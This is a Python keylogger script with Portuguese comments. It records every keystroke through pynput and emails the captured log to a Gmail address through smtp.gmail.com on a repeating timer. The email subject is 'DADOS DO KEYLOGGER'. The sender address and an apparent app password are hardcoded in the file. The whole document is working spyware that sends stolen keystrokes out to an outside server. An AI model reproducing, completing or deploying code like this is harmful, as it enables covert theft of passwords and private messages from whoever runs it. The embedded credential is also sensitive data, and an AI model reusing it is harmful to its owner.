from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
import smtplib
from email.mime.text import MIMEText
import smtplib
from email.mime.text import MIMEText

import smtplib
import ssl


log = ""

#config email
EMAIL_ADRESS = "vitor199v@gmail.com"
EMAIL_DESTINO = "vitor199v@gmail.com"
senha = "jmwa wynd ljov fgt"#senha 

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'DADOS DO KEYLOGGER'
        msg['From'] = EMAIL_ADRESS
        msg['To'] = EMAIL_DESTINO

        try:
            with smtplib.SMTP('smtp.gmail.com', 587) as server:
                server.starttls()
                server.login(EMAIL_ADRESS, senha)
                server.send_message(msg)
                server.quit()
                print("Email enviado com sucesso!")
        except Exception as e:
            print("Erro ao enviar email: ", e)

        log = ""


        #agendar o envio do próximo email em 60 segundos
        Timer(20, enviar_email).start()    


def on_press(key):
        global log
        try:
            log += key.char
        except AttributeError:
            if key == keyboard.Key.space:
                log += " "
            elif key == keyboard.Key.enter:
                log += "\n"
            elif key == keyboard.Key.backspace:
                log += "[BACKSPACE]"
            elif key == keyboard.Key.tab:
                log += "\t"
            elif key == keyboard.Key.esc:
                log += "[ESC]"
            else:
                pass #ignorar control    ,shift, etc

    # iniciar o keylogger e envio
with keyboard.Listener(on_press=on_press) as listener:
        
        enviar_email()        
        listener.join()